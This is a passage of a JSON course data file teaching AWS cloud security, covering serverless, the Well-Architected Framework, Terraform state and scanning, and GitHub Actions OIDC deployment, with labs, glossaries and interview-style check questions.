        "a": "AWS manages the servers, OS and runtime patching, but I own the function code and its dependencies, input validation, the execution role's permissions, who can invoke the function, how secrets are stored, logging and network settings if it runs in a VPC. Most serverless incidents come from code flaws, vulnerable libraries or over-broad roles."
      },
      {
        "q": "What is the difference between a Lambda execution role and its resource-based policy?",
        "a": "The execution role is the identity the function uses when it runs, so it controls what the function can call, such as reading a bucket. The resource-based policy controls who can invoke the function, such as API Gateway or an S3 bucket. Both must be least privilege, and invoke permissions for services should include SourceArn and SourceAccount conditions."
      },
      {
        "q": "An API Gateway endpoint uses API keys to protect it. Is that enough?",
        "a": "No. API keys are for identifying clients in usage plans and throttling, and they are easily shared or leaked; AWS says not to rely on them for authorisation. Use an IAM, JWT (Cognito or OIDC) or Lambda authoriser, plus throttling and WAF where relevant."
      },
      {
        "q": "How would you limit a denial-of-wallet attack on a public Lambda API?",
        "a": "Add authentication where possible, API Gateway throttling and usage limits, WAF rate-based rules, and reserved concurrency on the function to cap parallel runs. Set AWS Budgets alerts so unusual spend is noticed quickly. Caching responses where safe also reduces invocations."
      },
      {
        "q": "Why is EventBridge central to security automation?",
        "a": "AWS services and CloudTrail-recorded API calls arrive as events on the default bus, and rules can match specific actions, such as a bucket policy change, a GuardDuty finding or a new access key. Matching events can trigger Lambda or Step Functions within seconds to notify, check or fix. This turns detection into automatic response without polling."
      }
    ]
  },
  "a-wellarch": {
    "bg": "As customers built more on AWS, the same design mistakes kept appearing: single points of failure, no monitoring, open networks, runaway costs. AWS collected its architects' experience into the AWS Well-Architected Framework, first published as a whitepaper in 2015, then added the free Well-Architected Tool in the console in 2018. The framework now has six pillars, sustainability being the most recent addition in 2021. For a security engineer, the Security Pillar is a ready-made checklist and vocabulary, and Well-Architected reviews are a common way security findings reach engineering teams. Interviewers like to ask how you would review an architecture, and the pillars give you a structured answer.",
    "explain": [
      "The Well-Architected Framework is a set of design principles and questions for judging a cloud workload. It is not a certification or a compliance standard; it is a structured review that finds risks and agrees improvements.",
      {
        "h": "The six pillars"
      },
      {
        "ul": [
          "**Operational excellence**: run and monitor systems, improve processes, make small reversible changes, and treat operations as code.",
          "**Security**: protect data, systems and assets through identity, detection, infrastructure protection, data protection and incident response.",
          "**Reliability**: recover from failure and meet demand, using multiple AZs, automatic recovery, tested backups and limits awareness.",
          "**Performance efficiency**: use the right resource types and sizes and keep evaluating them as needs change.",
          "**Cost optimisation**: avoid unneeded cost, measure spend and use the right pricing model.",
          "**Sustainability**: reduce the environmental impact of running workloads, for example by improving utilisation."
        ]
      },
      "Pillars trade off against each other. Encrypting everything with customer managed keys adds some cost and operational work; multi-Region designs improve reliability but double the attack surface to secure. A good review makes the trade-off explicit and documents the decision.",
      {
        "h": "The Security Pillar in detail"
      },
      "The Security Pillar starts from design principles:",
      {
        "ul": [
          "Implement a strong identity foundation: least privilege, separation of duties, centralised identity, no long-term credentials.",
          "Maintain traceability: log and monitor all actions and changes, and alert automatically.",
          "Apply security at all layers: edge, VPC, load balancer, instance, OS, application, code.",
          "Automate security best practices: define controls as code in version control.",
          "Protect data in transit and at rest: classify data and use encryption, tokenisation and access control.",
          "Keep people away from data: reduce direct human access and manual processing.",
          "Prepare for security events: have incident response processes and practise them with simulations."
        ]
      },
      "Its best-practice areas are security foundations, identity and access management, detection, infrastructure protection, data protection, incident response and application security. Each area has questions such as \"How do you manage permissions for people and machines?\" and best practices identified by IDs like SEC03-BP02, each with an implementation guide. You will see the same areas map to the topics in the AWS cloud security phase.",
      {
        "h": "Running a review"
      },
      "In the console, the **AWS Well-Architected Tool** lets you define a workload, answer the questions pillar by pillar, and produces a report of **high-risk issues** (HRIs) and **medium-risk issues** (MRIs) with an improvement plan. **Lenses** add questions for specific domains, such as the Serverless Lens, the SaaS Lens, the Financial Services Industry Lens and generative AI lenses; you can also write custom lenses for your company's own standards. A review is a conversation with the workload team, not a test: the best ones happen early in design and again after major changes, and each finding gets an owner and a date.",
      {
        "code": "aws wellarchitected list-lenses --query 'LensSummaries[].LensName'\naws wellarchitected create-workload --workload-name shop-3tier \\\n  --description 'Phase 2 project' --environment PREPRODUCTION \\\n  --aws-regions ap-south-1 --lenses wellarchitected --review-owner you@example.com",
        "lang": "bash"
      },
      {
        "h": "How it relates to other tools"
      },
      "Well-Architected is about design and practice; it does not scan resources. Scanners complement it: AWS Security Hub's foundational best practices standard, AWS Config rules, Trusted Advisor checks and open-source Prowler check the actual configuration. The AWS Security Reference Architecture and the AWS Startup Security Baseline give concrete multi-account designs that follow the pillar. In an interview, a strong answer combines both: \"I would run a Well-Architected review with the team to understand design decisions, then validate with automated checks.\" AI assistants can help draft answers to review questions from architecture documents, but the value of a review comes from the team discussing real trade-offs.",
      {
        "h": "Common mistakes"
      },
      "Treating the review as a one-off box-ticking exercise. Answering questions without evidence (\"yes, we have least privilege\") instead of showing policies and logs. Running it only at the end, when changing the design is expensive. Ignoring the other pillars: a security control that makes the system unreliable or too costly will be removed by the next team under pressure. Accepting HRIs without a documented risk acceptance and owner."
    ],
    "terms": [
      [
        "Well-Architected Framework",
        "AWS's set of design principles and review questions for building secure, reliable, efficient and cost-effective workloads."
      ],
      [
        "Pillar",
        "One of six areas the framework covers: operational excellence, security, reliability, performance efficiency, cost optimisation and sustainability."
      ],
      [
        "Workload",
        "A set of components that together deliver business value, such as an app with its database and pipeline; the unit you review."
      ],
      [
        "Well-Architected Tool",
        "A free AWS console service for recording reviews, tracking risks and generating improvement plans."
      ],
      [
        "High-risk issue (HRI)",
        "A review finding the framework judges likely to cause significant negative impact."
      ],
      [
        "Lens",
        "An extra set of questions and best practices for a specific technology or industry, such as the Serverless Lens."
      ],
      [
        "Traceability",
        "Being able to see who did what and when, through logs and monitoring."
      ],
      [
        "Tokenisation",
        "Replacing sensitive data with a non-sensitive placeholder token, keeping the real value in a protected store."
      ],
      [
        "Trusted Advisor",
        "An AWS service that checks accounts against best practices for cost, security, fault tolerance, performance and service limits."
      ],
      [
        "Security Reference Architecture",
        "AWS's published guidance on how to deploy security services across a multi-account organisation."
      ],
      [
        "Risk acceptance",
        "A documented decision by an accountable owner to live with a known risk rather than fix it now."
      ]
    ],
    "lab": {
      "title": "Review your own project with the Well-Architected Tool",
      "cost": "Free",
      "steps": [
        "Open the AWS Well-Architected Tool in the console and choose Define workload. Name it after your 3-tier project, Region ap-south-1, environment pre-production, with the AWS Well-Architected Framework lens.",
        "Answer all Security Pillar questions honestly, using the 'Info' links for each best practice. Mark items 'None of these' when they are not done yet.",
        "Answer at least the Reliability questions about multi-AZ deployment and backups.",
        "Open the Improvement plan and list the high-risk issues.",
        "For the top three HRIs, open the linked best practice guide and write a one-line fix and which later phase topic covers it.",
        "Save a milestone so you can compare after improvements.",
        "Optionally try the free Well-Architected security workshop labs in your own account, deleting any resources they create."
      ],
      "verify": "Your workload shows a saved milestone with a list of HRIs, and you have a written plan with an owner (you) and a target week for the top three."
    },
    "resources": [
      {
        "t": "AWS Well-Architected Framework",
        "u": "https://docs.aws.amazon.com/wellarchitected/latest/framework/welcome.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Security Pillar - AWS Well-Architected Framework",
        "u": "https://docs.aws.amazon.com/wellarchitected/latest/security-pillar/welcome.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS Well-Architected Tool user guide",
        "u": "https://docs.aws.amazon.com/wellarchitected/latest/userguide/intro.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS Well-Architected",
        "u": "https://aws.amazon.com/architecture/well-architected/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Well-Architected security workshop",
        "u": "https://catalog.workshops.aws/well-architected-security/en-US",
        "k": "Lab",
        "free": true
      },
      {
        "t": "AWS Startup Security Baseline",
        "u": "https://docs.aws.amazon.com/prescriptive-guidance/latest/aws-startup-security-baseline/welcome.html",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Name the six pillars and give one security-relevant point for any two besides Security.",
        "a": "Operational excellence, security, reliability, performance efficiency, cost optimisation and sustainability. Under reliability, tested backups and multi-AZ designs also protect against ransomware and availability attacks. Under operational excellence, infrastructure as code and small reversible changes make security fixes repeatable and auditable."
      },
      {
        "q": "What are the Security Pillar's design principles?",
        "a": "Implement a strong identity foundation, maintain traceability, apply security at all layers, automate security best practices, protect data in transit and at rest, keep people away from data, and prepare for security events. Together they describe least-privilege identity, full logging, defence in depth, controls as code, encryption, reduced human access and practised incident response."
      },
      {
        "q": "A team asks you to 'do a security review' of their new app. How do you structure it?",
        "a": "I start with a Well-Architected style conversation using the Security Pillar areas: identity, detection, infrastructure protection, data protection, incident response and application security, asking for evidence. Then I validate with automated checks such as Security Hub, Prowler and IaC scanning. Findings are ranked by risk, each gets an owner and date, and anything not fixed gets a documented risk acceptance."
      },
      {
        "q": "How is a Well-Architected review different from a Security Hub score?",
        "a": "Security Hub checks the actual configuration of deployed resources against rules, but it cannot see design intent, processes or people. A Well-Architected review asks about practices like incident response plans, key management decisions and data classification. They complement each other: the review explains why, the scanner proves what."
      },
      {
        "q": "Give an example of a trade-off between the security and cost or reliability pillars.",
        "a": "Interface VPC endpoints for every service keep traffic private and allow endpoint policies, but each one costs per hour per AZ. Customer managed KMS keys give control and audit but add key cost and the risk that a mistaken key policy blocks access. The right answer depends on data sensitivity, and the decision should be documented."
      }
    ]
  },
  "a-terraform": {
    "bg": "Clicking in the console does not scale and leaves no record of why things are the way they are. Infrastructure as code (IaC) describes infrastructure in files that are versioned, reviewed and applied automatically. AWS CloudFormation arrived in 2011; HashiCorp released Terraform in 2014 with one language for many providers, and it became the most widely used IaC tool. In 2023 HashiCorp moved Terraform to the Business Source License, and the community created the open-source fork OpenTofu under the Linux Foundation; the language is almost the same. For security, IaC is a gift: you can review and scan changes before they exist, and rebuild known-good infrastructure quickly, but state files and pipelines become sensitive assets.",
    "explain": [
      "Terraform reads `.tf` files written in HCL (HashiCorp Configuration Language), compares them with what exists, and makes API calls to close the gap. It is **declarative**: you describe the end state, not the steps.",
      {
        "h": "Core concepts"
      },
      {
        "ul": [
          "**Providers** are plugins that talk to an API, such as `hashicorp/aws`. Pin their versions.",
          "**Resources** are things to create, such as `aws_s3_bucket`. **Data sources** read existing things.",
          "**Variables** are inputs, **outputs** are values to show or pass on, and **locals** are named expressions.",
          "**Modules** are reusable folders of Terraform, from your own repo or the public Terraform Registry.",
          "**State** is a JSON file recording which real resources Terraform manages and their attributes."
        ]
      },
      {
        "code": "terraform {\n  required_providers {\n    aws = { source = \"hashicorp/aws\", version = \"~> 5.0\" }\n  }\n  backend \"s3\" {\n    bucket       = \"acme-tfstate-123456789012\"\n    key          = \"shop/prod.tfstate\"\n    region       = \"ap-south-1\"\n    encrypt      = true\n    use_lockfile = true\n  }\n}\n\nprovider \"aws\" { region = \"ap-south-1\" }\n\nresource \"aws_s3_bucket\" \"logs\" {\n  bucket = \"acme-shop-logs-123456789012\"\n}\n\nresource \"aws_s3_bucket_public_access_block\" \"logs\" {\n  bucket                  = aws_s3_bucket.logs.id\n  block_public_acls       = true\n  block_public_policy     = true\n  ignore_public_acls      = true\n  restrict_public_buckets = true\n}",
        "lang": "hcl"
      },
      "The provider version shown is an example; check the registry for the current major version when you start.",
      {
        "h": "The workflow"
      },
      "`terraform init` downloads providers and configures the backend. `terraform fmt` and `terraform validate` check style and syntax. `terraform plan` shows exactly what will be created, changed or destroyed. `terraform apply` makes the changes. `terraform destroy` removes everything the configuration manages. In a team, the plan is posted on the pull request for review, and only the pipeline applies after merge, so nobody needs admin credentials on their laptop.",
      {
        "h": "State: the most sensitive file"
      },
      "State contains every attribute of every resource, which can include database passwords, private keys generated with the `tls` provider and other secrets **in plain text**, even if you marked variables as `sensitive` (that only hides them from CLI output). Protect it:",
      {
        "ul": [
          "Use a remote backend, such as an S3 bucket in a separate account with versioning, encryption (ideally SSE-KMS), Block Public Access and access only for the pipeline role. Recent Terraform versions support native S3 state locking with `use_lockfile`; older setups use a DynamoDB table for locking.",
          "Never commit `.tfstate` or `.terraform/` to Git; add them to `.gitignore`.",
          "Avoid putting secrets into Terraform at all: let RDS manage passwords in Secrets Manager, or create the secret outside and reference it. Newer Terraform versions add ephemeral values and write-only arguments that are not stored in state; check the docs for your version."
        ]
      },
      {
        "h": "Security scanning and drift"
      },
      "Because IaC is just text, scanners can check it before deployment. **Checkov**, **Trivy** (which absorbed tfsec) and **KICS** flag issues such as unencrypted buckets, `0.0.0.0/0` ingress or IAM wildcards. **TFLint** catches provider-specific errors. Policy-as-code tools (OPA/Conftest, HashiCorp Sentinel) enforce company rules on the plan; you will build these gates in the DevSecOps phase.",
      {
        "code": "terraform plan -out tfplan && terraform show -json tfplan > plan.json\ncheckov -d .                 # scan the code\ncheckov -f plan.json         # scan the resolved plan",
        "lang": "bash"
      },
      "**Drift** is when real infrastructure differs from code because someone changed it in the console. `terraform plan` reveals drift; regular plan jobs in CI can alert on it. Fix drift by updating code, not by more console clicks.",
      {
        "h": "Structuring code for many environments"
      },
      "Real projects have development, staging and production, often in separate AWS accounts. A common, safe pattern is one folder (or one state file) per environment that calls the same shared modules with different variables, and a separate pipeline role in each account. This keeps the blast radius small: a mistake in development state cannot destroy production. Terraform workspaces can also hold several states for one configuration, but separate folders and accounts make it clearer which environment you are changing. Tag every resource with owner, environment and data classification through the provider default_tags block, so security tools and cost reports can tell resources apart.",
      {
        "h": "Supply chain and common mistakes"
      },
      "Providers and public modules are code you run with admin-level cloud credentials. Pin versions, commit the `.terraform.lock.hcl` file (it records provider checksums), and prefer official or verified modules you have read. Other common mistakes: running Terraform with long-lived admin access keys on laptops, one giant state file for everything (a bad apply can touch all of it), applying without reading the plan, hard-coding account IDs and secrets, and using `terraform destroy` against the wrong workspace. AI assistants write Terraform well, but they often produce outdated arguments (for example the old inline `acl` on `aws_s3_bucket`) or permissive defaults, so always run `plan` and a scanner on their output."
    ],
    "terms": [
      [
        "Infrastructure as code (IaC)",
        "Defining infrastructure in version-controlled files that tools apply automatically."
      ],
      [
        "Declarative",
        "Describing the desired end state and letting the tool work out the steps."
      ],
      [
        "HCL",
        "HashiCorp Configuration Language, the syntax of Terraform files."
      ],
      [
        "Provider",
        "A Terraform plugin that translates resources into a specific API's calls, such as the AWS provider."
      ],
      [
        "Resource / data source",
        "A resource is something Terraform creates and manages; a data source reads something that already exists."
      ],
      [
        "Module",
        "A reusable folder of Terraform configuration with its own inputs and outputs."
      ],
      [
        "State file",
        "Terraform's JSON record of the real resources it manages, which can contain secrets in plain text."
      ],
      [
        "Backend",
        "Where Terraform stores state, such as an S3 bucket, and how it locks it."
      ],
      [
        "State locking",
        "Preventing two people or jobs from changing the same state at the same time."
      ],
      [
        "Plan / apply",
        "Plan previews the changes Terraform would make; apply performs them."
      ],
      [
        "Drift",
        "Differences between real infrastructure and its code, usually from manual changes."
      ],
      [
        "Lock file",
        ".terraform.lock.hcl, which records exact provider versions and checksums so every run uses the same code."
      ],
      [
        "OpenTofu",
        "An open-source fork of Terraform maintained under the Linux Foundation after Terraform's 2023 licence change."
      ],
      [
        "Checkov",
        "An open-source scanner that finds security misconfigurations in IaC files and plans."
      ],
      [
        "CloudFormation",
        "AWS's own IaC service using JSON or YAML templates."
      ]
    ],
    "lab": {
      "title": "Terraform a secure bucket with remote state and a scan",
      "cost": "Free tier",
      "steps": [
        "Install Terraform (or OpenTofu) from the official site if you do not already have it, plus Checkov with `pip install checkov` in a virtual environment.",
        "Authenticate with an IAM Identity Center profile (`aws sso login --profile lab`, then `export AWS_PROFILE=lab`); do not create access keys.",
        "Create a state bucket by hand once (versioning on, BPA on, default encryption) and write the configuration from the explanation with your names.",
        "Run `terraform init`, `terraform fmt`, `terraform validate` and `terraform plan`, and read every line of the plan before `terraform apply`.",
        "Open the state bucket and confirm the state object exists. Download it and look at what it contains, then delete your local copy.",
        "Run `checkov -d .` and fix at least two findings (for example add versioning and server-side encryption resources), or document why you skip them.",
        "Change the bucket's tags in the console, then run `terraform plan` and observe the drift it reports; apply to restore the code's version.",
        "Run `terraform destroy`, then empty and delete the state bucket."
      ],
      "verify": "terraform plan after apply shows 'No changes', Checkov's failed count drops after your fixes, and plan detects the manual tag change as drift."
    },
    "resources": [
      {
        "t": "Get started with Terraform on AWS",
        "u": "https://developer.hashicorp.com/terraform/tutorials/aws-get-started",
        "k": "Course",
        "free": true
      },
      {
        "t": "Terraform state",
        "u": "https://developer.hashicorp.com/terraform/language/state",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Backend type: s3",
        "u": "https://developer.hashicorp.com/terraform/language/backend/s3",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS provider documentation (Terraform Registry)",
        "u": "https://registry.terraform.io/providers/hashicorp/aws/latest/docs",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OpenTofu documentation",
        "u": "https://opentofu.org/docs/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Checkov",
        "u": "https://www.checkov.io/",
        "k": "Tool",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Why is the Terraform state file sensitive and how do you protect it?",
        "a": "It stores every attribute of managed resources, which can include passwords and keys in plain text, and anyone who can change it can confuse or hijack future applies. Store it in a remote backend such as a dedicated S3 bucket with encryption, versioning, Block Public Access, locking and access limited to the pipeline role and a few admins. Never commit it to Git, and keep secrets out of Terraform where possible."
      },
      {
        "q": "What does terraform plan give a security reviewer?",
        "a": "An exact list of resources to be created, changed or destroyed and the attribute values, before anything happens. A reviewer can spot a new 0.0.0.0/0 rule, a deleted log bucket or a wildcard policy in the pull request, and scanners like Checkov can check the JSON plan automatically. It turns infrastructure changes into reviewable diffs."
      },
      {
        "q": "Someone fixed a production security group in the console during an incident. What happens next in an IaC shop?",
        "a": "The next plan will show drift and, if applied, Terraform would revert the fix. The change must be copied into code through a pull request as soon as possible so the code matches reality. Afterwards the team should review why the console was needed and whether break-glass access was logged."
      },
      {
        "q": "How do you reduce supply-chain risk from Terraform providers and modules?",
        "a": "Pin provider and module versions, commit the lock file so checksums are verified, use official or verified providers and modules you have reviewed, and keep them updated deliberately with something like Dependabot. Run Terraform in a pipeline with a scoped role rather than with personal admin keys, so a malicious module has less to abuse."
      },
      {
        "q": "Terraform or CloudFormation: how would you choose?",
        "a": "CloudFormation is native to AWS, needs no state management because AWS keeps it, and integrates with StackSets and Control Tower. Terraform works across many providers, including GitHub and other clouds, has a large module ecosystem and is common in job descriptions. Either is fine for security if changes go through review, scanning and a pipeline; consistency within the company matters most."
      }
    ]
  },
  "a-cicd": {
    "bg": "Continuous integration and continuous delivery (CI/CD) automate building, testing and deploying every change, replacing error-prone manual releases. GitHub Actions, launched for general use in 2019, runs these pipelines directly from a repository. Pipelines need cloud credentials to deploy, and for years the norm was to store long-lived AWS access keys as repository secrets, which leaked through logs, compromised dependencies and malicious pull requests. OpenID Connect (OIDC) federation lets the pipeline get short-lived AWS credentials on each run with no stored key at all. Supply-chain incidents such as the 2025 compromise of the popular tj-actions/changed-files action showed that the pipeline itself is now a prime target.",
    "explain": [
      "A pipeline is code with powerful credentials that runs automatically, often on input from strangers (pull requests). Securing it means controlling what runs, with which permissions, and which credentials it can get.",
      {
        "h": "GitHub Actions basics"
      },
      "A **workflow** is a YAML file in `.github/workflows/`. It runs on **events** (push, pull_request, schedule, manual `workflow_dispatch`). It contains **jobs**, which run on **runners** (GitHub-hosted virtual machines or your self-hosted machines), and each job has **steps** that run shell commands or reusable **actions** such as `actions/checkout`. **Secrets** are encrypted values exposed to workflows, and **environments** (like `production`) can require reviewers before a job runs.",
      {
        "h": "How OIDC federation works"
      },
      {
        "ul": [
          "Once, in AWS, you create an **IAM OIDC identity provider** for `https://token.actions.githubusercontent.com` with audience `sts.amazonaws.com`.",
          "You create an IAM role whose trust policy allows `sts:AssumeRoleWithWebIdentity` from that provider, with conditions on the token's `sub` claim restricting which repository, branch or environment may assume it.",
          "On each run, the job (with `id-token: write` permission) asks GitHub for a signed JWT describing the run: repository, ref, environment, workflow.",
          "The `aws-actions/configure-aws-credentials` action sends the JWT to STS, which checks the signature and conditions and returns temporary credentials that expire, by default after an hour."
        ]
      },
      {
        "code": "{\n  \"Effect\": \"Allow\",\n  \"Principal\": {\"Federated\": \"arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com\"},\n  \"Action\": \"sts:AssumeRoleWithWebIdentity\",\n  \"Condition\": {\n    \"StringEquals\": {\n      \"token.actions.githubusercontent.com:aud\": \"sts.amazonaws.com\",\n      \"token.actions.githubusercontent.com:sub\": \"repo:acme/shop-infra:environment:production\"\n    }\n  }\n}",
        "lang": "json"
      },
      "The `sub` condition is the critical line. A trust policy without it, or with a wildcard like `repo:*`, lets **any GitHub repository in the world** assume your role, which security researchers have found in real accounts. Scope it to one repository and, for production, one environment or the main branch.",
      {
        "code": "name: deploy\non:\n  push:\n    branches: [main]\npermissions:\n  id-token: write   # allow requesting the OIDC token\n  contents: read\njobs:\n  apply:\n    runs-on: ubuntu-latest\n    environment: production   # requires approval if configured\n    steps:\n      - uses: actions/checkout@<full-commit-sha>\n      - uses: aws-actions/configure-aws-credentials@<full-commit-sha>\n        with:\n          role-to-assume: arn:aws:iam::123456789012:role/gha-shop-deploy\n          aws-region: ap-south-1\n      - run: terraform init && terraform apply -auto-approve",
        "lang": "yaml"
      },
      "Compare this with the old pattern. A stored access key is valid until someone rotates it, works from anywhere in the world, and is copied into every repository and fork setting that needs it. If it leaks through a log, a malicious dependency or a former employee, nothing ties its use back to a pipeline run. With OIDC there is nothing to steal at rest: each credential is minted for one run, expires quickly, and CloudTrail records the AssumeRoleWithWebIdentity call with the repository and run details in the token claims, so every deployment can be traced back to a commit and the person who approved it. AWS also supports the same federation for other OIDC providers, and IAM Roles Anywhere covers workloads outside the cloud that use X.509 certificates instead.",
      {
        "h": "Hardening the workflow"
      },
      {
        "ul": [
          "**Least-privilege token**: set top-level `permissions:` to the minimum; the default `GITHUB_TOKEN` should be read-only in organisation settings.",
          "**Separate roles**: a read-only plan role for pull requests and a deploy role usable only from the protected main branch or production environment.",
          "**Pin actions to a full commit SHA**, not a tag like `@v4`; tags can be moved by whoever controls the action, which is how compromised actions spread. Dependabot can keep SHAs updated.",
          "**Untrusted input**: never use `pull_request_target` with a checkout of the pull request's code, and never put `${{ github.event.pull_request.title }}` or similar directly into a `run:` script; pass them through environment variables. Both patterns have led to real repository takeovers.",
          "**Environments with required reviewers** before production deploys, plus branch protection so workflows cannot be changed without review (add `.github/workflows/` to CODEOWNERS).",
          "**Self-hosted runners** should never run jobs from public repositories, because a fork's pull request could run code on your machine; prefer ephemeral runners."
        ]
      },
      {
        "h": "Tools and common mistakes"
      },
      "Traditional CI tools include Jenkins, GitLab CI and AWS CodePipeline; the same OIDC pattern exists for GitLab, Bitbucket and Azure DevOps. For scanning workflow files, zizmor and actionlint find dangerous patterns, OpenSSF Scorecard rates repository practices, and StepSecurity Harden-Runner monitors runner network traffic. GitHub Copilot and other assistants can write workflows quickly but often omit `permissions:` and use unpinned tags, so review their output against this checklist. The most common mistakes: stored access keys still in secrets after moving to OIDC, trust policies without a `sub` condition, one admin role for every job, and secrets printed to logs by debug commands."
    ],
    "terms": [
      [
        "CI/CD",
        "Continuous integration and continuous delivery or deployment: automatically building, testing and releasing every change."
      ],
      [
        "Workflow",
        "A GitHub Actions YAML file defining when and how automation runs."
      ],
      [
        "Job / step",
        "A job is a set of steps that run on one runner; a step is a single command or action."
      ],
      [
        "Runner",
        "The machine that executes a job, either GitHub-hosted or self-hosted."
      ],
      [
        "Action",
        "A reusable step published in a repository, such as actions/checkout."
      ],
      [
        "GitHub environment",
        "A named deployment target with its own secrets and protection rules such as required reviewers."
      ],
      [
        "OIDC",
        "OpenID Connect: an identity layer on OAuth 2.0 that issues signed tokens describing who someone or something is."
      ],
      [
        "OIDC identity provider (IAM)",
        "An IAM object that tells AWS to trust tokens from an external issuer such as GitHub."
      ],
      [
        "AssumeRoleWithWebIdentity",
        "The STS API that exchanges an OIDC token for temporary AWS credentials."
      ],
      [
        "sub claim",
        "The subject field in the OIDC token, describing the repository and branch or environment of the run."
      ],
      [
        "GITHUB_TOKEN",
        "A temporary token GitHub gives each workflow run to call the GitHub API, with configurable permissions."
      ],
      [
        "Pinning to a SHA",
        "Referring to an action by its full commit hash so the code cannot change underneath you."
      ],
      [
        "pull_request_target",
        "A workflow trigger that runs with the base repository's secrets and permissions, dangerous when combined with untrusted pull request code."
      ],
      [
        "Supply-chain attack",
        "Compromising software you depend on, such as an action or library, to attack its users."
      ]
    ],
    "lab": {
      "title": "Deploy from GitHub Actions to AWS with OIDC, no keys",
      "cost": "Free tier",
      "steps": [
        "In IAM > Identity providers > Add provider, choose OpenID Connect, provider URL `https://token.actions.githubusercontent.com`, audience `sts.amazonaws.com`.",
        "Create a role 'Web identity' for that provider, set GitHub organisation, repository and branch in the wizard, and check the generated trust policy contains a specific `sub` condition. Attach a small policy, for example `s3:ListAllMyBuckets` only.",
        "In a private repository, add a workflow like the example (with `id-token: write`) that runs `aws sts get-caller-identity` and `aws s3 ls`.",
        "Look up the current commit SHA for each action's latest release on its GitHub releases page and pin to it.",
        "Push to main and read the run log: the caller identity should be the assumed role session, with no secrets configured in the repository.",
        "Change the trust policy `sub` to a different branch name, re-run, and confirm the assume step fails with an access denied error. Restore it.",
        "Create a `production` environment with yourself as required reviewer and change the `sub` to `repo:OWNER/REPO:environment:production`; confirm the job waits for approval.",
        "Check CloudTrail Event history for `AssumeRoleWithWebIdentity` events, then delete the role and identity provider when finished if you are not keeping them for the phase project."
      ],
      "verify": "The workflow lists buckets with no AWS secrets stored in GitHub, fails when the sub claim does not match, and CloudTrail shows AssumeRoleWithWebIdentity with your repository in the event."
    },
    "resources": [
      {
        "t": "GitHub Actions documentation",
        "u": "https://docs.github.com/en/actions",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Configuring OpenID Connect in Amazon Web Services (GitHub Docs)",
        "u": "https://docs.github.com/en/actions/how-tos/secure-your-work/security-harden-deployments/oidc-in-aws",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Security hardening for GitHub Actions",
        "u": "https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Create an OpenID Connect (OIDC) identity provider in IAM",
        "u": "https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles_providers_create_oidc.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "aws-actions/configure-aws-credentials",
        "u": "https://github.com/aws-actions/configure-aws-credentials",
        "k": "Tool",
        "free": true
      },
      {
        "t": "Keeping your GitHub Actions and workflows secure: Preventing pwn requests",
        "u": "https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/",
        "k": "Article",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Explain how GitHub Actions gets AWS credentials with OIDC.",
        "a": "The job requests a signed JWT from GitHub's OIDC provider describing the run, including repository and branch or environment in the sub claim. It sends the token to STS AssumeRoleWithWebIdentity for a role whose trust policy trusts GitHub's provider and checks aud and sub. STS verifies the signature and conditions and returns temporary credentials that expire, so no long-lived key is ever stored."
      },
      {
        "q": "You find a role trusting token.actions.githubusercontent.com with only an aud condition. What is the risk?",
        "a": "Without a sub condition, any workflow in any GitHub repository, including an attacker's, can request a token with that audience and assume the role. That gives outsiders whatever permissions the role has. I would immediately add a StringEquals sub condition for the specific repository and branch or environment, then review CloudTrail for AssumeRoleWithWebIdentity calls from unknown repositories."
      },
      {
        "q": "Why pin third-party actions to a commit SHA?",
        "a": "Tags and branches can be moved to point at new code, so if an action's maintainer account is compromised, every workflow using @v4 runs the malicious version with your secrets and cloud role. A full commit SHA is immutable. Use Dependabot to propose SHA updates so pinning does not mean never updating."
      },
      {
        "q": "How would you design pipeline roles for a Terraform repository?",
        "a": "A read-only plan role assumable from pull request runs, so reviewers see the plan without the pipeline being able to change anything. A separate apply role assumable only from the main branch or a production environment with required reviewers. Each role is scoped to what Terraform manages, and state bucket access is limited to these roles."
      },
      {
        "q": "What is dangerous about putting github.event.pull_request.title directly into a run step?",
        "a": "The expression is substituted into the shell script before it runs, so an attacker can make a pull request whose title contains shell commands, such as a backtick or $(...) sequence, which then execute on the runner with the job's token and credentials. Pass such values through an env variable and reference it as a quoted shell variable instead."
      }
    ]
  }
});
